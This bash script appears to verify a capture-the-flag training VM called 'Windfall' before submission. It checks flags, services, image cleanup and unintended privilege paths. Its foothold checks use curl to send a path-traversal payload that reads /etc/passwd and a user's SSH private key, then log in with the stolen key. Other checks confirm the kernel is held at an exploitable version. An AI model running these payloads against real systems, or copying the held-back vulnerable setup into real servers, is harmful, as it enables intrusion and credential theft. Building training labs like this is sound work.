#!/usr/bin/env bash
# Windfall — pre-submission verification
#
# Every check maps to a stated HTB submission requirement or to a defect that would
# break the intended path. Run as root on the finished VM. A single FAIL means the
# image is not ready to submit.

set -uo pipefail

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; NC='\033[0m'
PASS=0; FAILED=0
sect() { echo -e "\n${CYAN}── $1 ─────────────────────────────${NC}"; }
chk()  { local d="$1"; shift; if "$@" &>/dev/null; then echo -e " ${GREEN}PASS${NC}  $d"; PASS=$((PASS+1));
         else echo -e " ${RED}FAIL${NC}  $d"; FAILED=$((FAILED+1)); fi; }
note() { echo -e " ${YELLOW}CHECK${NC} $1"; }

[[ $EUID -eq 0 ]] || { echo "Run as root"; exit 1; }

DEV=developer
DEV_HOME=/home/$DEV
TRAV='..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd'

sect "Platform requirements"
chk "OS is Ubuntu 24/26 or Debian 13" \
    bash -c '. /etc/os-release; [[ ( $ID == ubuntu && $VERSION_ID =~ ^(24|26)\.04$ ) || ( $ID == debian && $VERSION_ID == 13 ) ]]'
chk "Hostname is exactly 'windfall'"        bash -c '[[ $(hostname) == windfall ]]'
chk "windfall.htb resolves locally"          bash -c 'getent hosts windfall.htb'
chk "Locale is en_US"                        bash -c 'grep -q en_US /etc/default/locale'
chk "Root filesystem under 15 GB"            bash -c '[[ $(df --output=used -BG / | tail -1 | tr -dc 0-9) -lt 15 ]]'
chk "netplan removed"                        bash -c '[[ ! -d /etc/netplan ]]'
chk "/etc/network/interfaces present"        test -f /etc/network/interfaces

sect "Flags"
chk "user.txt is 32 hex chars (MD5 format)"  bash -c "grep -Eqx '[0-9a-f]{32}' $DEV_HOME/user.txt"
chk "root.txt is 32 hex chars (MD5 format)"  bash -c "grep -Eqx '[0-9a-f]{32}' /root/root.txt"
chk "user.txt owned root:$DEV"               bash -c "[[ \$(stat -c '%U:%G' $DEV_HOME/user.txt) == root:$DEV ]]"
chk "user.txt mode 644"                      bash -c "[[ \$(stat -c '%a' $DEV_HOME/user.txt) == 644 ]]"
chk "root.txt owned root:root"               bash -c "[[ \$(stat -c '%U:%G' /root/root.txt) == root:root ]]"
chk "root.txt mode 640"                      bash -c "[[ \$(stat -c '%a' /root/root.txt) == 640 ]]"
chk "flags differ from each other"           bash -c "[[ \$(cat $DEV_HOME/user.txt) != \$(cat /root/root.txt) ]]"

sect "Services and exposure"
chk "nginx active"                           systemctl is-active --quiet nginx
chk "windmill active"                        systemctl is-active --quiet windmill
chk "postgresql active"                      systemctl is-active --quiet postgresql
chk "windmill runs as user 'windmill'"       bash -c '[[ $(systemctl show windmill -p User --value) == windmill ]]'
chk "port 80 reachable"                      curl -sf -o /dev/null http://127.0.0.1/
chk "Windmill 8000 is loopback-only"         bash -c '! ss -tlnH | grep -q "0.0.0.0:8000\|\[::\]:8000"'
chk "PostgreSQL 5432 is loopback-only"       bash -c '! ss -tlnH | grep -q "0.0.0.0:5432\|\[::\]:5432"'
note "External listeners (must be 22 and 80 only):"
ss -tlnH | awk '{print $4}' | grep -Ev '^(127\.0\.0\.1|\[::1\]|127\.0\.0\.53)' | sort -u | sed 's/^/         /'

sect "Foothold — CVE-2026-29059"
chk "Windmill reports v1.603.0"              bash -c "curl -sf http://127.0.0.1/api/version | grep -q '1\.603\.0'"
chk "traversal reads /etc/passwd via nginx"  bash -c "curl -sf 'http://127.0.0.1/api/w/default/jobs_u/get_log_file/$TRAV' | grep -q '^root:'"
chk "traversal reveals the developer user"   bash -c "curl -sf 'http://127.0.0.1/api/w/default/jobs_u/get_log_file/$TRAV' | grep -q '^developer:'"
chk "traversal reads developer id_rsa"       bash -c "curl -sf 'http://127.0.0.1/api/w/default/jobs_u/get_log_file/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fhome%2fdeveloper%2f.ssh%2fid_rsa' | grep -q 'PRIVATE KEY'"
chk "stolen key actually logs in"            bash -c "ssh -i $DEV_HOME/.ssh/id_rsa -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=10 $DEV@127.0.0.1 id"
chk "endpoint is genuinely unauthenticated"  bash -c "[[ \$(curl -s -o /dev/null -w '%{http_code}' 'http://127.0.0.1/api/w/default/jobs_u/get_log_file/$TRAV') == 200 ]]"
chk "no vuln-simulation shim on the box"     bash -c '! ls /opt/*/vuln_proxy.py /usr/local/bin/vuln_proxy.py 2>/dev/null | grep -q .'

sect "Privilege escalation — CVE-2026-31431"
chk "kernel is 6.8.0-<117 (Copy Fail window)" \
    bash -c '[[ $(uname -r | cut -d- -f1) == 6.8.0 && $(uname -r | cut -d- -f2) -lt 117 ]]'
chk "algif_aead loadable"                    modinfo algif_aead
chk "algif_aead not blacklisted"             bash -c '! grep -rqs algif_aead /etc/modprobe.d/'
chk "kernel held from apt upgrades"          bash -c "apt-mark showhold | grep -q \"linux-image-\$(uname -r)\""
chk "unattended-upgrades disabled"           bash -c '! systemctl is-enabled --quiet unattended-upgrades'

sect "Unintended paths"
chk "no sudoers entry for $DEV"              bash -c "! grep -rqs '^[^#]*$DEV' /etc/sudoers /etc/sudoers.d/"
chk "$DEV holds no privileged group"         bash -c "! id -nG $DEV | tr ' ' '\n' | grep -Exq 'sudo|admin|lxd|docker|disk|shadow|adm'"
chk "no non-distro SUID binaries"            bash -c "[[ -z \$(comm -13 <(printf '%s\n' /usr/bin/su /usr/bin/mount /usr/bin/umount /usr/bin/sudo /usr/bin/passwd /usr/bin/chsh /usr/bin/chfn /usr/bin/newgrp /usr/bin/gpasswd /usr/bin/fusermount3 /usr/bin/pkexec /usr/lib/dbus-1.0/dbus-daemon-launch-helper /usr/lib/openssh/ssh-keysign /usr/libexec/polkit-agent-helper-1 | sort) <(find / -xdev -perm -4000 -type f 2>/dev/null | sort)) ]]"
chk "no world-writable files outside /tmp"   bash -c "[[ -z \$(find / -xdev -type f -perm -0002 -not -path '/tmp/*' -not -path '/var/tmp/*' -not -path '/proc/*' 2>/dev/null) ]]"
chk "no cron jobs for $DEV"                  bash -c "! crontab -l -u $DEV 2>/dev/null | grep -q ."
chk "no Windmill superadmin token in env"    bash -c "! grep -q SUPERADMIN_SECRET /etc/windmill.env"
chk "Windmill default password rotated"      bash -c "[[ \$(curl -s -o /dev/null -w '%{http_code}' -X POST http://127.0.0.1/api/auth/login -H 'Content-Type: application/json' -d '{\"email\":\"admin@windmill.dev\",\"password\":\"changeme\"}') != 200 ]]"
chk "no planted hint/TODO files in \$HOME"   bash -c "! ls $DEV_HOME/notes.txt $DEV_HOME/TODO* 2>/dev/null | grep -q ."
chk "Docker is not installed"                bash -c '! command -v docker'

sect "Image cleanliness"
chk "root .bash_history -> /dev/null"        bash -c '[[ $(readlink /root/.bash_history) == /dev/null ]]'
chk "$DEV .bash_history -> /dev/null"        bash -c "[[ \$(readlink $DEV_HOME/.bash_history) == /dev/null ]]"
chk "history files root-owned"               bash -c "[[ \$(stat -c %U /root/.bash_history) == root ]]"
chk "credential caches removed"              bash -c '! ls /root/.windfall-* 2>/dev/null | grep -q .'
chk "build scripts not on the image"         bash -c '! ls /root/build /root/windfall 2>/dev/null | grep -q .'
chk "no authorized_keys beyond developer's"  bash -c "[[ ! -s /root/.ssh/authorized_keys ]]"

echo ""
echo -e "${CYAN}Result: ${GREEN}${PASS} passed${NC} / ${RED}${FAILED} failed${NC}"
echo ""
note "verify.sh cannot judge these — confirm them by hand:"
cat << 'EOF'
         - Copy Fail PoC runs end to end and yields uid=0, twice, on a fresh boot
         - The Windmill UI renders with real seeded content and no placeholder text
         - VM RAM <= 2 GB and vCPU <= 2 in the hypervisor settings
         - Exported in VMware Workstation or VirtualBox format
         - linpeas.sh and lse.sh flag nothing beyond the intended id_rsa permission
         - Machine survives a full reboot with the flags and services intact
EOF
[[ $FAILED -eq 0 ]] || exit 1
